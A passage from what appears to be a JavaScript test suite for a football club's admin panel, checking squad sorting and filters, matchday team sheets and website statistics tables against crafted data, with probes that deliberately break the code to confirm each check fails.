      const NEW = { num: 993, first: 'Crafted', last: 'Newsigning', position: 'Winger', season: '26/27', from: '2026-12-09' };
      const cCtx = PR.boot({ rows: withRoster([]), transform: patchAdds([NEW]) });
      const cOffer = await PR.openPanel(cCtx, 'squad');
      const cBtn = cOffer.body.querySelector('[data-import-players]');
      check('a signing the archive cannot prove is still offered for import', !!cBtn);
      if (cBtn) {
        cCtx.store.writes.length = 0;
        cBtn.click();
        for (let i = 0; i < 120; i += 1) await Promise.resolve();
        await PR.settle(cCtx);
        const cw = cCtx.store.writes.filter((x) => x.op === 'upsert' && x.t === 'player_photos');
        const cStat = cw.filter((x) => x.k === 'roster:status').pop();
        const entry = (((cStat || {}).d || {}).status || {})[String(NEW.num)] || {};
        check('adopting him writes the status row, so he is not published as Not at the club',
          !!entry[NEW.season],
          cStat ? JSON.stringify(((cStat.d || {}).status || {})[String(NEW.num)] || {}) : 'no status write');
        check('and that row carries the day he signed',
          JSON.stringify(entry[NEW.season] || {}).includes(NEW.from),
          JSON.stringify(entry[NEW.season] || {}));
      }
    }

    /* AND THE OFFER GOES AWAY once the club owns him. On the NAME, step for
       step with playerIdentity() in dataset.mjs, because that is what the
       file retires itself on: matched on the number instead, a man saved
       under a different shirt would be offered for ever. */
    const ownCtx = PR.boot({
      rows: withRoster([{ num: 901, first: ADD.first, last: ADD.last, position: 'Winger' }]),
      transform: patchAdds([ADD]),
    });
    const own = await PR.openPanel(ownCtx, 'squad');
    check('once the club has saved him the offer disappears, whatever shirt he was given',
      !/not in the database yet/.test(own.body.textContent)
        && !own.body.querySelector('[data-import-players]'),
      own.body.textContent.replace(/\s+/g, ' ').slice(0, 160));

    /* AND A NUMBER THAT IS SOMEBODY ELSE'S IS NEVER ADOPTED. The roster
       merges BY NUMBER, so importing then would RENAME a real player rather
       than add anybody - silent, and it falsifies somebody who is actually
       at the club. The guard the file already has on the site's side. */
    const takenCtx = PR.boot({
      rows: withRoster([{ num: ADD.num, first: 'Somebody', last: 'Else', position: 'Defender' }]),
      transform: patchAdds([ADD]),
    });
    const taken = await PR.openPanel(takenCtx, 'squad');
    check('a number the club has since given to somebody else is not offered',
      !taken.body.querySelector('[data-import-players]'),
      taken.body.textContent.replace(/\s+/g, ' ').slice(0, 160));

    /* An empty list is the resting state and the screen must look normal. */
    const noneCtx = PR.boot({ rows, transform: patchAdds([]) });
    const none = await PR.openPanel(noneCtx, 'squad');
    check('with nothing to adopt the squad screen draws normally',
      !/not in the database yet/.test(none.body.textContent) && none.html.length > 200,
      `${none.html.length} bytes`);
  }

  /* ==========================================================================
     SQUAD AND STAFF

     Two things a club expects of a squad list and this screen did neither.
     Both are asked of the RENDERED rows, because both were the kind of fault
     that looks fine in the source: one order of alphabetical instead of
     another, and a filter default. */
  {
    const seed = JSON.parse(
      fs.readFileSync(path.join(ROOT, 'control-seed.js'), 'utf8')
        .replace(/^window\.SA_SEED=/, '').trim().replace(/;$/, '')
    );
    const sctx = PR.boot({ rows });
    const sq = await PR.openPanel(sctx, 'squad');
    const allRows = sq.body.querySelectorAll('tr[data-num]');
    const nameOfRow = (t) => t.querySelector('b').textContent;
    const openOn = allRows.filter((t) => !t.hidden).map(nameOfRow);

    /* TWO HALVES, AND THE FIRST FIX ONLY DID ONE OF THEM.

       Sorting by surname was right and invisible: the column printed "Andrew
       Allen, Michael Brabrook, Kafele Brown", so reading down the first
       letters gave A, M, K, E, L, C and the table was reported as unsorted.
       A correct order nobody can see is not an order.

       So the column must READ in order, and it must be the SURNAME order -
       neither alone is enough. A first-name sort displayed first-name-first
       reads in order too, and would pass the first check on its own. */
    check('the squad column reads in alphabetical order as displayed',
      openOn.join('|') === openOn.slice().sort((a, b) => a.localeCompare(b)).join('|'),
      openOn.slice(0, 6).join(' / '));

    /* Surnames come from the seed, not from the last word of the name,
       because "Jim El Bayati" files under E. */
    const shownAs = {};
    (seed.squad || []).forEach((pl) => {
      shownAs[pl.name] = (pl.last && pl.first) ? pl.last + ', ' + pl.first : pl.name;
    });
    const wrong = openOn.filter((n) => !Object.values(shownAs).includes(n));
    check('the squad list shows the surname first, so the order is visible',
      wrong.length === 0 && openOn.every((n) => n.indexOf(', ') > 0),
      wrong.length ? `not a "Surname, First" form: ${wrong.slice(0, 3).join(', ')}`
        : openOn.slice(0, 3).join(' / '));

    /* IT OPENS ON WHO IS HERE. 37 players, of whom 21 are at the club: the
       list somebody came to work on was outnumbered by the one they had not. */
    check('the squad screen opens on the players who are actually at the club',
      openOn.length < allRows.length && openOn.length > 0,
      `${openOn.length} shown of ${allRows.length} rows`);

    const chip = (label) => sq.body.querySelectorAll('[data-filter]')
      .filter((c) => c.textContent.replace(/\s+/g, ' ').trim().indexOf(label) === 0)[0];
    const atClub = chip('At the club');
    check('the button that is pressed says what is being shown',
      !!atClub && atClub.getAttribute('aria-pressed') === 'true'
        && atClub.textContent.replace(/\D+/g, '') === String(openOn.length),
      atClub ? atClub.textContent.replace(/\s+/g, ' ') : 'no "At the club" filter');

    /* Anybody retired, departed or moved into coaching is OUT of the opening
       view and still in the record. Hiding somebody from the screen that
       edits them would be a worse bug than the one being fixed. */
    const gone = allRows.filter((t) => t.hidden).map(nameOfRow);
    check('players who have left are out of the opening view, not out of the record',
      gone.length > 0 && gone.every((n) => !openOn.includes(n)),
      `${gone.length} hidden`);

    const everyone = chip('Everyone');
    check('everyone is one press away', !!everyone, 'an "Everyone" filter must exist');
    if (everyone) {
      everyone.click();
      const after = sctx.doc.querySelectorAll('#panel-squad tr[data-num]')
        .filter((t) => !t.hidden);
      check('pressing Everyone brings back every player the club has had',
        after.length === allRows.length,
        `${after.length} shown of ${allRows.length}`);
    }

    /* PROBE: sort on the full name again - the exact bug - and the order
       check must go red while every other check here still passes. */
    const firstNameCtx = PR.boot({
      rows,
      transform: (src, file) => (file === 'control-squad.js'
        ? bust(src, /\.last\|\|(\w+)\.name\)/, '.name||$1.name)')
        : src),
    });
    const fn = await PR.openPanel(firstNameCtx, 'squad');
    const fnNames = fn.body.querySelectorAll('tr[data-num]').filter((t) => !t.hidden)
      .map(nameOfRow);
    check('probe: sorting on the full name again breaks the surname check',
      fnNames.length > 0
        && fnNames.join('|') !== fnNames.slice().sort((a, b) => a.localeCompare(b)).join('|'),
      `${fnNames.length} names, ${fnNames.slice(0, 4).join(', ')}`);

    /* PROBE: open on everyone again and the opening-view check must go red.

       AIMED AT THE MINIFIED FORM. `showOnly` is renamed by the minifier, so a
       probe written against the source name found nothing, bust threw, the
       shell turned that into "could not be downloaded", and the check below
       compared nought visible rows with nought rows and passed. Two things
       came out of that: the initialiser is matched by shape rather than by a
       name the minifier owns, and openPanel now refuses to return at all
       while a chunk has failed. */
    const allCtx = PR.boot({
      rows,
      transform: (src, file) => (file === 'control-squad.js'
        ? bust(src, /,(\w+)="squad",/, ',$1="all",')
        : src),
    });
    const ao = await PR.openPanel(allCtx, 'squad');
    const aoRows = ao.body.querySelectorAll('tr[data-num]');
    check('probe: opening on everyone again breaks the opening-view check',
      aoRows.length > 0 && aoRows.filter((t) => !t.hidden).length === aoRows.length,
      `${aoRows.filter((t) => !t.hidden).length} visible of ${aoRows.length} rows`);
  }

  /* ==========================================================================
     A POSITION NOBODY STATED IS NOT GOALKEEPER

     The dialog's position dropdown listed four words and nothing empty, so a
     player whose position has never been recorded opened it with Goalkeeper
     showing - the first option, with nothing selected - and saving anything
     else about him wrote that down. Two men were added with no position and
     this is the screen they would have been corrected on. Asked of the
     rendered dialog. */
  {
    /* A CRAFTED PLAYER WITH NO POSITION, because the archive's first row has
       one and the check would then pass on a player the bug cannot touch:
       probing it with the fix removed showed exactly that. */
    const ph = (rows.player_photos || []).slice();
    const at = ph.findIndex((r) => r.key === 'roster:s2627');
    const was = at > -1 ? ((ph[at].data || {}).players || []) : [];
    const blankRow = {
      key: 'roster:s2627',
      data: { ...(at > -1 ? ph[at].data : {}), players: [...was, { num: 198, first: 'Noposition', last: 'Aaaardvark', position: '' }] },
    };
    if (at > -1) ph[at] = blankRow; else ph.push(blankRow);
    const pctx = PR.boot({ rows: { ...rows, player_photos: ph } });
    const sq2 = await PR.openPanel(pctx, 'squad');
    const row = sq2.body.querySelectorAll('tr[data-num]')
      .filter((t) => t.getAttribute('data-num') === '198')[0];
    const edit = row && row.querySelector('[data-edit-player]');
    check('the crafted player with no position is on the squad screen', !!edit,
      row ? 'row present, no edit button' : 'no row');
    if (edit) {
      PR.click(edit);
      await PR.settle(pctx);
      PR.flushMutations(pctx.doc.body);
      await PR.settle(pctx);
      const sel = pctx.doc.querySelector('#p-pos');
      const opts = sel ? sel.querySelectorAll('option') : [];
      const first = opts[0];
      check('a position nobody has stated is offered as nothing, not as goalkeeper',
        !!first && first.getAttribute('value') === '' && !/goalkeeper/i.test(first.textContent),
        first ? `first option: ${first.textContent}` : 'no position dropdown');
      /* And the blank is what the dialog OPENS on, or the fix is cosmetic:
         the browser selects the first option when none is marked, so what
         this asks is that nothing carrying a real position is marked. */
      const chosen = opts.filter((o) => o.getAttribute('selected') != null);
      check('an unstated position opens on the blank rather than on a real one',
        opts.length > 1 && chosen.length === 0,
        chosen.map((o) => o.textContent).join(',') || 'nothing marked selected');
    }
  }

  /* ==========================================================================
     A PLAYER ADDED ON THE SQUAD SCREEN CAN BE NAMED STRAIGHT AWAY

     Adding a player writes `roster:s2627`, and the match form and the matchday
     squad both built their lists from the build's seed alone - so a signing
     made on Saturday could not be put on Sunday's team sheet until somebody
     published in between. Asked of the rendered screens with a crafted record,
     through every route that leads to a team sheet. */
  {
    const NEW_NAME = 'Testy Newsigning';
    const photos = (rows.player_photos || []).slice();
    const at = photos.findIndex((r) => r.key === 'roster:s2627');
    const prior = at > -1 ? ((photos[at].data || {}).players || []) : [];
    const signedRow = {
      key: 'roster:s2627',
      data: { ...(at > -1 ? photos[at].data : {}), players: [...prior, { num: 199, first: 'Testy', last: 'Newsigning', position: 'Midfielder' }] },
    };
    if (at > -1) photos[at] = signedRow; else photos.push(signedRow);
    /* A FIXTURE TO ENTER AND A MATCHDAY TO PICK FOR, whatever the diary holds.
       These checks went red the week the club's fixtures table was empty,
       having caught nothing, so a week without one gets a crafted fixture. */
    const soon = new Date(Date.now() + 7 * 864e5);
    const soonIso = soon.toISOString().slice(0, 10);
    const probeFx = [{
      key: `f${soonIso.replace(/-/g, '')}-probe`,
      data: {
        iso: soonIso, date: soon.toLocaleDateString('en-GB', { day: '2-digit', month: 'short', year: 'numeric' }),
        kick: '10:30', home: "Sue's Angels FC", away: 'Probe Rovers FC',
        venue: 'The Reeves Sports Club', competition: 'League Eight', kind: 'fixture',
      },
    }];
    const signedRows = {
      ...rows, player_photos: photos,
      fixtures: (rows.fixtures || []).length ? rows.fixtures : probeFx,
    };
    /* A picker that BUILDS the sheet prints the position beside the name
       ("Testy Newsigning (Midfielder)"). This asked for the bare name, which
       only the after-the-sheet pickers print, and those fall back to the whole
       club only while a match has no team sheet - so it passed while the
       newest result had none and failed from the first one that did. */
    const offersName = (root) => root.querySelectorAll('option')
      .filter((o) => {
        const t = o.textContent.trim();
        return t === NEW_NAME || t.startsWith(`${NEW_NAME} (`);
      }).length > 0;
    const afterClick = async (c, el) => {
      PR.click(el); await PR.settle(c); PR.flushMutations(c.doc.body); await PR.settle(c);
      return c.doc.querySelector('.modal-backdrop');
    };
    const editorFromResults = async (c) => {
      const r = await PR.openPanel(c, 'results');
      const btn = r.body.querySelectorAll('tr[data-key] [data-edit]')[0];
      return btn ? afterClick(c, btn) : null;
    };

    const rc = PR.boot({ rows: signedRows });
    const ed = await editorFromResults(rc);
    check('a player added on the Squad screen can be picked for a team sheet before anybody publishes',
      !!ed && offersName(ed), ed ? `${ed.querySelectorAll('option').length} options, not him` : 'no editor opened');
    check('the match editor offers a photo for the written report',
      !!ed && !!ed.querySelector('[data-photo-for="m-polished"]'));

    const fc = PR.boot({ rows: signedRows });
    const fx = await PR.openPanel(fc, 'fixtures');
    const fxBtn = fx.body.querySelectorAll('[data-fx-result]')[0];
    const fxModal = fxBtn ? await afterClick(fc, fxBtn) : null;
    check('so can one whose result is entered from a fixture',
      !!fxBtn && !!fxModal && offersName(fxModal), fxBtn ? 'Enter result opened without him' : 'no fixture to enter');

    const mc = PR.boot({ rows: signedRows });
    const md = await PR.openPanel(mc, 'matchday');
    const slots = md.body.querySelectorAll('[data-slot]');
    check('and named in a matchday squad', slots.length > 0 && offersName(md.body),
      `${slots.length} slots`);

    /* AN UNDATED FIXTURE DOES NOT LEAD THE SCREEN.

       `fixtureIso` is the empty string for a fixture with no date whose key
       carries no day either, and the empty string sorts before every real
       date, so the one match nobody knows the date of led the screen the club
       picks a matchday squad on. It was live on 28 October 2026: the squad for
       TSM Rovers on 1 November was being typed under a heading reading Celtic
       Swans, the President's Cup tie still waiting on a draw.

       CRAFTED, never read off the shipped fixtures. A check over real rows
       would pass today with no rule implemented at all - there is usually
       exactly one fixture waiting - and would go red or vacuous the week the
       club's list changed shape. */
    {
      const twoFx = [
        { key: 'f2627-cup-r2-undated', data: { home: "Sue's Angels FC", away: 'Crafted Undated FC', date: '', kind: 'fixture' } },
        { key: 'f29991107-dated', data: { home: "Sue's Angels FC", away: 'Crafted Dated FC', date: '07 Nov 2999', kick: '11:00', kind: 'fixture' } },
      ];
      const oc = PR.boot({ rows: { ...signedRows, fixtures: twoFx } });
      const om = await PR.openPanel(oc, 'matchday');
      const head = (om.body.textContent || '').slice(0, 400);
      const opts = om.body.querySelectorAll('#md-which option').map((o) => (o.textContent || '').trim());
      check('the matchday screen leads on the dated fixture, not the one with no date',
        /Crafted Dated FC/.test(head) && !/Crafted Undated FC/.test(head.split('Crafted Dated FC')[0]),
        head.replace(/\s+/g, ' ').slice(0, 120));
      check('and the undated one is still offered, last',
        opts.length === 2 && /Crafted Undated FC/.test(opts[1]) && /No date yet/.test(opts[1]),
        opts.join(' | ') || 'no picker');
    }

    /* THE ELEVEN AND THE BENCH. Enter result puts the first eleven in the
       starting eleven and the rest on the bench, and the screen used to call
       all sixteen "Player N". */
    const labelsOf = (root) => root.querySelectorAll('[data-slot]')
      .map((s) => ((s.parentNode.querySelector('.field__label') || {}).textContent || '').trim());
    const mdLabels = labelsOf(md.body);
    check('the matchday squad says which picks start and which are substitutes',
      mdLabels.filter((t) => /^Starter \d+$/.test(t)).length === 11
        && mdLabels.filter((t) => /^Substitute \d+$/.test(t)).length === 5,
      mdLabels.slice(9, 13).join(' / '));

    const firstVals = (slots[0] ? slots[0].querySelectorAll('option') : [])
      .filter((o) => o.getAttribute('value')).map((o) => o.getAttribute('value'));
    const textOfVal = (v) => ((slots[0].querySelectorAll('option')
      .filter((o) => o.getAttribute('value') === v)[0] || {}).textContent || '').trim();
    const squadFx = (signedRows.fixtures || []).map((r) => ({
      ...r,
      data: { ...(r.data || {}), squad: firstVals.slice(0, 3).map(Number), squadStarters: 2 },
    }));
    const mc2 = PR.boot({ rows: { ...signedRows, fixtures: squadFx } });
    const md2 = await PR.openPanel(mc2, 'matchday');
    const s2 = md2.body.querySelectorAll('[data-slot]');
    const dupOpt = s2.length > 1
      ? s2[1].querySelectorAll('option').filter((o) => o.getAttribute('value') === firstVals[0])[0] : null;
    check('a player picked in one slot is not offered again in another',
      firstVals.length > 2 && !!dupOpt && dupOpt.hasAttribute('disabled') && s2[0].value === firstVals[0],
      dupOpt ? 'still offered' : 'no option to test');
    check('a saved bench stays on the bench rather than moving up into the eleven',
      s2.length === 16 && s2[1].value === firstVals[1] && s2[2].value === '' && s2[11].value === firstVals[2],
      `starter 3 "${s2[2] && s2[2].value}", substitute 1 "${s2[11] && s2[11].value}"`);

    const copyBtn = md2.body.querySelectorAll('[data-copy-squad]')[0];
    if (copyBtn) { PR.click(copyBtn); await PR.settle(mc2); }
    const outEl = md2.body.querySelectorAll('[data-copy-out]')[0];
    const outText = outEl ? String(outEl.value || '') : '';
    check('Copy for WhatsApp lists the eleven and then the substitutes, by name',
      !!copyBtn && /Starting eleven/.test(outText) && /Substitutes/.test(outText)
        && outText.indexOf(textOfVal(firstVals[0])) > -1
        && outText.indexOf(textOfVal(firstVals[2])) > outText.indexOf('Substitutes'),
      outText.slice(0, 140) || 'nothing produced');

    /* PROBE: call the bench "Player" again and the labelling check must fail.
       Aimed at the words, which the minifier leaves alone. */
    const benchProbe = PR.boot({
      rows: signedRows,
      transform: (src, file) => (file === 'control-matchday.js' ? bust(src, /Substitute /, 'Player ') : src),
    });
    const bp = await PR.openPanel(benchProbe, 'matchday');
    const bpLabels = labelsOf(bp.body);
    check('probe: calling the bench "Player" again breaks the starters-and-substitutes check',
      bpLabels.length === 16 && bpLabels.filter((t) => /^Substitute \d+$/.test(t)).length === 0,
      bpLabels.slice(10, 13).join(' / '));

    /* PROBE: ignore the Squad screen's record and the team sheet must lose him.
       Aimed at the record's key, which the minifier cannot rename. */
    const blind = PR.boot({
      rows: signedRows,
      transform: (src, file) => (file === 'control-match.js' ? bust(src, /"roster:s2627"/, '"roster:ignored"') : src),
    });
    const bed = await editorFromResults(blind);
    check('probe: ignoring the Squad screen\'s record takes the new player back off the team sheet',
      !!bed && !offersName(bed) && bed.querySelectorAll('option').length > 11,
      bed ? `${bed.querySelectorAll('option').length} options` : 'no editor opened');

    const nc = PR.boot({ rows });
    const news = await PR.openPanel(nc, 'news');
    const nb = news.body.querySelectorAll('[data-new]')[0];
    const nm = nb ? await afterClick(nc, nb) : null;
    check('the article editor offers a photo in the body of the article',
      !!nm && !!nm.querySelector('[data-photo-for="a-body"]'), nb ? 'no photo field' : 'no Write an article button');
  }

  /* ==========================================================================
     WEBSITE STATS

     Every check here hands the shipped screen crafted rows and reads what came
     out, rather than grepping the file for the rule. The panel's own history
     is the argument: a correct filter attached to one dropdown of nine, and
     field hints wired to nothing, both passed checks that asked only whether
     the mechanism existed. */
  {
    /* CURRENT period. Figures chosen so every total below can be checked by
       hand: index.html is 10 + 4 across two zones, squad.html 6 + 1 across two
       days, and the player page is there to exercise the section grouping. */
    const statRows = [
      { day: '2026-09-01', path: '/index.html', zone: 'Europe/London', source: '', device: 'mobile', views: 10, seconds_total: 300, depth_total: 500 },
      { day: '2026-09-01', path: '/index.html', zone: 'America/New_York', source: 'google.com', device: 'desktop', views: 4, seconds_total: 200, depth_total: 200 },
      { day: '2026-09-02', path: '/squad.html', zone: 'Europe/London', source: 'facebook.com', device: 'mobile', views: 6, seconds_total: 120, depth_total: 300 },
      /* A zone the map has never heard of. It must become its region, not
         vanish and not be guessed at. */
      { day: '2026-09-02', path: '/squad.html', zone: 'Antarctica/Troll', source: '', device: '', views: 1, seconds_total: 10, depth_total: 50 },
      { day: '2026-09-02', path: '/players/joe.html', zone: 'Europe/London', source: '', device: 'mobile', views: 3, seconds_total: 90, depth_total: 180 },
    ];
    /* The period BEFORE, which is a different query and must not be mixed in
       with the one above: 24 against 6 is up 300%. */
    const prevRows = [
      { day: '2026-08-04', path: '/index.html', zone: 'Europe/London', source: '', device: 'mobile', views: 3, seconds_total: 30, depth_total: 150 },
      { day: '2026-08-05', path: '/squad.html', zone: 'Europe/London', source: '', device: 'mobile', views: 3, seconds_total: 30, depth_total: 150 },
    ];
    /* The hourly table, which carries no zone, no source and no device by
       design. 20:00 is the busiest hour at 9 + 7. */
    const hourRows = [
      { day: '2026-09-01', hour: 20, path: '/index.html', views: 9 },
      { day: '2026-09-01', hour: 9, path: '/index.html', views: 5 },
      { day: '2026-09-02', hour: 20, path: '/squad.html', views: 7 },
    ];
    /* The route table: an arrival from Instagram, a direct arrival and one
       move from one page to another. */
    const routeRows = [
      { day: '2026-09-01', came_from: 'instagram.com', path: '/programme.html', views: 6 },
      { day: '2026-09-02', came_from: '', path: '/index.html', views: 4 },
      { day: '2026-09-02', came_from: '/programme.html', path: '/squad.html', views: 3 },
    ];
    /* Tagged links and clicks (010): one tag, a download and a donation. */
    const tagRows = [
      { day: '2026-09-01', tag: 'insta-story', path: '/programme.html', views: 5 },
    ];
    const eventRows = [
      { day: '2026-09-01', path: '/programme.html', kind: 'download', target: '/assets/programme/f.pdf', count: 8 },
      { day: '2026-09-02', path: '/index.html', kind: 'donate', target: 'buy.stripe.com', count: 2 },
    ];
    /* Towns (011): Kingston nine, Glasgow three, New York one. Journeys: ten
       reached the home page directly, four of those went on to the squad,
       one of those to a player, and six came from Instagram to the programme
       and stopped. So the home page alone ended six, home then squad ended
       three, and there were sixteen journeys. */
    const placeRows = [
      { day: '2026-09-01', country: 'GB', region: 'ENG', city: 'Kingston upon Thames', lat: '51.4', lon: '-0.3', views: 9 },
      { day: '2026-09-02', country: 'GB', region: 'SCT', city: 'Glasgow', lat: '55.9', lon: '-4.3', views: 3 },
      { day: '2026-09-02', country: 'US', region: 'NY', city: 'New York', lat: '40.7', lon: '-74.0', views: 1 },
    ];
    const trailRows = [
      { day: '2026-09-01', trail: '>/index.html', views: 10 },
      { day: '2026-09-01', trail: '>/index.html>/squad.html', views: 4 },
      { day: '2026-09-02', trail: '>/index.html>/squad.html>/players/a.html', views: 1 },
      { day: '2026-09-02', trail: 'instagram.com>/programme.html', views: 6 },
    ];
    /* The detail (012), each row chosen so its figure is worked out by hand in
       the check that reads it. */
    const detailRows = {
      page_heat: [
        { day: '2026-09-01', path: '/programme.html', device: 'mobile', kind: 'click', section: 'pr-get', x: 5, y: 40, count: 6 },
        { day: '2026-09-01', path: '/programme.html', device: 'mobile', kind: 'dead', section: 'pr-hero', x: 10, y: 10, count: 2 },
        { day: '2026-09-02', path: '/programme.html', device: 'desktop', kind: 'rage', section: 'pr-hero', x: 10, y: 11, count: 1 },
      ],
      page_scroll: [
        { day: '2026-09-01', path: '/programme.html', band: 10, views: 2 },
        { day: '2026-09-01', path: '/programme.html', band: 5, views: 1 },
        { day: '2026-09-01', path: '/programme.html', band: 2, views: 1 },
      ],
      page_sections: [{ day: '2026-09-01', path: '/programme.html', section: 'pr-get', views: 3, seconds_total: 45 }],
      page_media: [0, 25, 50, 75, 100].map((mark, i) => ({ day: '2026-09-01', path: '/matches/r1.html', kind: 'video', media: '/assets/video/goal.mp4', mark, count: [4, 3, 2, 2, 1][i] })),
      page_perf: [
        { day: '2026-09-01', path: '/index.html', device: 'mobile', metric: 'lcp', bucket: 5, count: 3 },
        { day: '2026-09-01', path: '/index.html', device: 'mobile', metric: 'lcp', bucket: 9, count: 1 },
      ],
      page_errors: [{ day: '2026-09-01', path: '/index.html', kind: 'resource', file: '/assets/x.webp', message: 'img', count: 2 }],
      page_context: [
        { day: '2026-09-01', dimension: 'inapp', value: 'Instagram', views: 3 },
        { day: '2026-09-01', dimension: 'inapp', value: 'none', views: 9 },
      ],
      page_funnel: [[1, 10], [2, 4], [3, 1]].map(([step, views]) => ({ day: '2026-09-01', funnel: 'join', step, views })),
      page_fields: [
        { day: '2026-09-01', form: 'enquiry-trial', field: 'email', event: 'focus', count: 5 },
        { day: '2026-09-01', form: 'enquiry-trial', field: 'email', event: 'leave', count: 2 },
      ],
      audience_views: [{ day: '2026-09-01', path: '/index.html', source_kind: 'social', device: 'mobile', views: 7, seconds_total: 140 }],
      audience_places: [{ day: '2026-09-01', country: 'GB', region: 'ENG', city: 'Kingston upon Thames', lat: '51.4', lon: '-0.3', views: 7 }],
      audience_events: [{ day: '2026-09-01', kind: 'outbound', target: 'sportingsolutions.co.uk', count: 2 }],
      page_returning: [
        { day: '2026-09-01', kind: 'new', visits: '1', gap: '', views: 3 },
        { day: '2026-09-02', kind: 'returning', visits: '2-3', gap: 'within a week', views: 1 },
      ],
      privacy_choices: [
        { day: '2026-09-01', stats: true, sponsor: true, return_visits: false, count: 3 },
        { day: '2026-09-01', stats: false, sponsor: false, return_visits: false, count: 1 },
      ],
    };
    const DETAIL_RE = /^(page_heat|page_scroll|page_sections|page_media|page_perf|page_errors|page_context|page_funnel|page_fields|audience_views|audience_places|audience_events|page_returning|privacy_choices)\?/;
    const detailOf = (q) => { const m = DETAIL_RE.exec(q || ''); return m ? detailRows[m[1]] : null; };
    const seenQueries = [];
    const serve = (method, q) => {
      seenQueries.push(q);
      if (detailOf(q)) return detailOf(q);
      if (/page_places\?/.test(q)) return placeRows;
      if (/page_trails\?/.test(q)) return trailRows;
      if (/page_stats_hourly\?/.test(q)) return hourRows;
      if (/page_routes\?/.test(q)) return routeRows;
      if (/page_tags\?/.test(q)) return tagRows;
      if (/page_events\?/.test(q)) return eventRows;
      if (/day=lt\./.test(q)) return prevRows;
      return statRows;
    };
    const ctx = await PR.boot({ rows: { rest: serve } });
    const host = await PR.openPanel(ctx, 'stats');
    const text = host.body.textContent.replace(/\s+/g, ' ');

    /* Where a view came from and where it landed, cell by cell, so a table
       that printed the right words in the wrong columns fails. */
    check('the route section pairs the sending site with the page it landed on',
      /<td>instagram\.com<\/td><td>\/programme\.html<\/td><td><b>6<\/b><\/td>/.test(host.html)
        && /<td>Direct or unknown<\/td><td>\/index\.html<\/td><td><b>4<\/b><\/td>/.test(host.html),
      host.html.slice(host.html.indexOf('route through'), host.html.indexOf('route through') + 400));
    check('the route section lists a move from one page to the next',
      /<td>\/programme\.html<\/td><td>\/squad\.html<\/td><td><b>3<\/b><\/td>/.test(host.html),
      'no programme to squad row');

    /* PROBE: point the query at a table that does not exist and both route
       checks must stop finding their rows. */
    const noRouteCtx = await PR.boot({
      rows: { rest: serve },
      transform: (src, file) => (file === 'control-stats.js'
        ? bust(src, 'page_routes?select=', 'page_routesX?select=')
        : src),
    });
    const noRoute = (await PR.openPanel(noRouteCtx, 'stats')).html;
    check('probe: with no route rows the route checks notice',
      !/<td>instagram\.com<\/td><td>\/programme\.html<\/td>/.test(noRoute)
        && !/<td>\/programme\.html<\/td><td>\/squad\.html<\/td>/.test(noRoute),
      'the route checks would pass without the route table');

    /* Where people left: a page's views less the views that came from it.
       The programme had 6 in and 3 went on to the squad; the home page had 4
       in and nobody went on. Cell by cell, so a table that printed the right
       numbers in the wrong columns fails. */
    check('where people left counts the views no later view came from',
      /<td>\/programme\.html<\/td><td><b>6<\/b><\/td><td>3<\/td><td><b>3<\/b><\/td><td>50%<\/td>/.test(host.html)
        && /<td>\/index\.html<\/td><td><b>4<\/b><\/td><td>0<\/td><td><b>4<\/b><\/td><td>100%<\/td>/.test(host.html),
      'no exit rows');
    check('arrivals are split by kind day by day, with moves between pages beside them',
      /<td>Wednesday 2 Sep<\/td><td>0<\/td><td>0<\/td><td>0<\/td><td>4<\/td><td>3<\/td><td><b>7<\/b><\/td>/.test(host.html)
        && /<td>Tuesday 1 Sep<\/td><td>0<\/td><td>6<\/td><td>0<\/td><td>0<\/td><td>0<\/td><td><b>6<\/b><\/td>/.test(host.html),
      'no day-by-kind rows');
    check('a tagged link is reported with the page it opened',
      /<td>insta-story<\/td><td>\/programme\.html<\/td><td><b>5<\/b><\/td>/.test(host.html), 'no tag row');
    check('the screen builds a tagged link to copy',
      /data-tag-out/.test(host.html) && /\?from=insta-story/.test(host.html), 'no link builder');
    check('clicks are counted by kind',
      /<td>Downloads<\/td><td><b>8<\/b><\/td>/.test(host.html)
        && /<td>Donate button<\/td><td><b>2<\/b><\/td>/.test(host.html), 'no click kinds');
    check('the screen is seven chapters with a rail that jumps to each',
      (host.html.match(/data-jump="st-/g) || []).length === 7
        && (host.html.match(/class="cpst__ch" id="st-/g) || []).length === 7, 'chapters');
    check('with no views today the glance says so rather than showing the period',
      /Nothing recorded yet today/.test(host.html), 'the glance claimed figures for today');

    /* PROBE: take the tag and click tables away and those checks must fail. */
    const noClickCtx = await PR.boot({
      rows: { rest: serve },
      transform: (src, file) => (file === 'control-stats.js'
        ? bust(bust(src, 'page_events?select=', 'page_eventsX?select='), 'page_tags?select=', 'page_tagsX?select=')
        : src),
    });
    const noClick = (await PR.openPanel(noClickCtx, 'stats')).html;
    check('probe: with no tag or click rows those checks notice',
      !/<td>insta-story<\/td><td>\/programme/.test(noClick) && !/<td>Downloads<\/td><td><b>8/.test(noClick),
      'the tag and click checks would pass without their tables');

    /* Towns, regions and countries, cell by cell. */
    check('towns are listed with their views and share',
      /<td>Kingston upon Thames<\/td><td><b>9<\/b><\/td><td>69%<\/td>/.test(host.html), 'no town row');
    check('a country code is named and a UK region is named in words',
      /<td>United Kingdom<\/td><td><b>12<\/b><\/td>/.test(host.html)
        && /<td>Scotland<\/td><td><b>3<\/b><\/td>/.test(host.html), 'no country or region row');
    check('the UK close-up marks the towns inside it and the world marks every town',
      (host.html.match(/class="cpuk__hit"/g) || []).length === 5
        && /data-tip="Glasgow: 3 views, 23%"/.test(host.html), 'map markers');
    const tripText = host.body.textContent.replace(/\s+/g, ' ');
    check('a journey that ended is counted once, less the journeys that went further',
      /Direct or unknown ?→ ?\/index\.html ?6 journeys/.test(tripText)
        && /Direct or unknown ?→ ?\/index\.html ?→ ?\/squad\.html ?3 journeys/.test(tripText)
        && /instagram\.com ?→ ?\/programme\.html ?6 journeys/.test(tripText)
        && /<b>16<\/b> journeys/.test(host.html), tripText.slice(tripText.indexOf('Journeys through'), tripText.indexOf('Journeys through') + 300));
    check('the flow draws ribbons between the steps of a journey',
      (host.html.match(/class="cpfl__link/g) || []).length >= 4, 'no flow');
    check('the explorer says what came just before and just after a page, leaving included',
      /<td>Direct or unknown<\/td><td><b>10<\/b><\/td>/.test(host.html)
        && /<td>Left the site<\/td><td><b>6<\/b><\/td>/.test(host.html)
        && /<td>\/squad\.html<\/td><td><b>4<\/b><\/td>/.test(host.html), 'no before and after');

    /* ---- The detail (012) ---- */
    check('the heatmap draws clicks, clicks on nothing and repeated clicks for the busiest page',
      (host.html.match(/class="cphm__cell"/g) || []).length === 1
        && (host.html.match(/class="cphm__dead"/g) || []).length === 1
        && (host.html.match(/class="cphm__rage"/g) || []).length === 1, 'heat cells');
